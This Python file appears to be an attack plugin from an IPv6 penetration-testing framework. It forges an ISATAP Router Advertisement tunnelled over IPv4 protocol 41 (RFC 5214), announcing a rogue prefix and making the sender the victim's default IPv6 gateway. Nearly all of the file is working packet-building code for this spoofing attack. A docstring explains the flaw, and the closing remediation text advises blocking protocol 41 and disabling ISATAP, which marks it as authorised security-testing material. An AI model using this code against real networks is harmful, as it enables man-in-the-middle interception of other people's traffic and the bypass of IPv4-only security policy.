"""ISATAP rogue-router / PRL spoofing (survey 7.x).

Root cause: ISATAP (RFC 5214) treats the IPv4 network as a single non-broadcast
multiple-access (NBMA) link and tunnels IPv6 over IPv4 protocol 41. A host builds an
ISATAP interface identifier ``[0000|0200]:5EFE:<IPv4>`` (RFC 5214 Sec 6.1) and finds its
router through a Potential Router List (PRL), then unicasts Router Solicitations (protocol
41) to the PRL router and autoconfigures from the Router Advertisements it gets back. ISATAP
defines no authentication of that exchange, so an attacker who can send protocol-41 traffic
to the victim's ISATAP interface can forge the Router Advertisement: announce a prefix and
set itself as the router, becoming the victim's default IPv6 gateway over the tunnel (MITM),
or silently turn IPv6 on inside an IPv4-only-policed site (RFC 7123). This module emits that
IPv4-encapsulated rogue ISATAP RA so you can confirm whether the host/boundary accepts it.
"""
from __future__ import annotations

from ipaddress import IPv4Address, IPv6Address

from scapy.layers.inet import IP
from scapy.layers.inet6 import ICMPv6ND_RA, ICMPv6NDOptPrefixInfo, IPv6
from scapy.layers.l2 import Ether

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire

_PREF = {"low": 3, "medium": 0, "high": 1}


class ISATAPSpoof(AttackPlugin):
    id = "tunnels-isatap-spoof"
    name = "ISATAP rogue router (PRL spoof)"
    category = "tunnels"
    aliases = ("isatap-spoof", "isatap")
    description = (
        "Forge an IPv4-encapsulated (protocol 41) ISATAP Router Advertisement to the victim's "
        "ISATAP interface, announcing a rogue prefix and the attacker as router (RFC 5214) - "
        "become its default IPv6 gateway over the tunnel, or turn IPv6 on past IPv4-only policy."
    )
    survey_ref = "7.2"
    rfc_refs = ("RFC 5214 Sec 6.1", "RFC 5214 Sec 8", "RFC 6169 Sec 3.4", "RFC 7123",
                "RFC 4861 Sec 4.6")
    severity = "high"
    dangerous = True
    requires_root = True
    efficacy = (
        "Effective where the host runs ISATAP and accepts an RA from an attacker that can "
        "reach its ISATAP interface with protocol 41 (no PRL authentication); blocking or "
        "inspecting protocol 41 (RFC 7123) and not enabling ISATAP defeat it."
    )

    # ISATAP interface identifier / link-local address (RFC 5214 Sec 6.1):
    # IID = [0000:5EFE | 0200:5EFE]:<32-bit IPv4>; link-local = fe80::/64 + IID.
    @staticmethod
    def _isatap_lladdr(ipv4: str, public: bool | None = None) -> str:
        addr = IPv4Address(ipv4)
        # RFC 5214 Sec 6.1: the "u" bit (0200 form) is set only when the embedded IPv4 is
        # globally unique, else cleared (0000). Default: derive it from the address range,
        # so a global-IPv4 host gets the link-local it actually assigns to its ISATAP
        # interface; --public forces the 0200 form regardless.
        if public is None:
            public = addr.is_global
        mid = 0x0200 if public else 0x0000
        iid = (mid << 48) | (0x5EFE << 32) | int(addr)
        return str(IPv6Address((0xFE80 << 112) | iid))

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("outer-src", "attacker (rogue router) outer IPv4 source",
                         default="203.0.113.9"),
            PluginOption("outer-dst", "victim ISATAP host outer IPv4 destination",
                         default="192.0.2.2"),
            PluginOption("isatap-prefix", "rogue IPv6 prefix to announce (pref/len)",
                         default="2001:db8:1515::/64"),
            PluginOption("lifetime", "RA router lifetime in seconds (0 = withdraw default router)",
                         default=1800, type=int),
            PluginOption("preference", "RA router preference", default="high",
                         choices=["low", "medium", "high"]),
            PluginOption("public", "force the public-IPv4 ISATAP IID form (0200:5efe); "
                         "default derives the u-bit from the address range",
                         default=False, is_flag=True),
            PluginOption("src", "override inner ISATAP source (attacker) link-local",
                         default=None),
            PluginOption("dst", "override inner ISATAP destination (victim) link-local",
                         default=None),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ARP resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        osrc = ctx.opt("outer-src", "203.0.113.9")
        odst = ctx.opt("outer-dst", "192.0.2.2")
        # --public forces the 0200 form on both inner addresses; without it each inner
        # link-local derives its u-bit from its own IPv4 range (RFC 5214 Sec 6.1).
        force_public = True if bool(ctx.opt("public", False)) else None

        inner_src = ctx.opt("src") or self._isatap_lladdr(osrc, force_public)
        inner_dst = ctx.opt("dst") or self._isatap_lladdr(odst, force_public)

        prefix, _, plen = str(ctx.opt("isatap-prefix", "2001:db8:1515::/64")).partition("/")
        plen = int(plen or 64)
        lifetime = int(ctx.opt("lifetime", 1800))
        prf = _PREF.get(ctx.opt("preference", "high"), 1)

        ra = (ICMPv6ND_RA(routerlifetime=lifetime, prf=prf)
              / ICMPv6NDOptPrefixInfo(prefix=prefix, prefixlen=plen, L=1, A=1,
                                      validlifetime=lifetime, preferredlifetime=lifetime))

        nmac = wire.peer_mac_v4(odst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        # Ether | outer IPv4 proto 41 | inner IPv6 (ISATAP link-local) | ICMPv6 RA
        return [Ether(src=src_mac, dst=nmac) / IP(src=osrc, dst=odst)
                / IPv6(src=inner_src, dst=inner_dst, hlim=255) / ra]

    def remediation(self) -> str:
        return (
            "Do not run ISATAP where it is not required, and block/inspect IPv4 protocol 41 at "
            "security boundaries (RFC 7123 / RFC 6169 Sec 3.4) so a forged ISATAP RA cannot "
            "reach host tunnel interfaces. Where ISATAP is used, restrict the PRL to trusted "
            "routers and filter protocol 41 to those endpoints."
        )
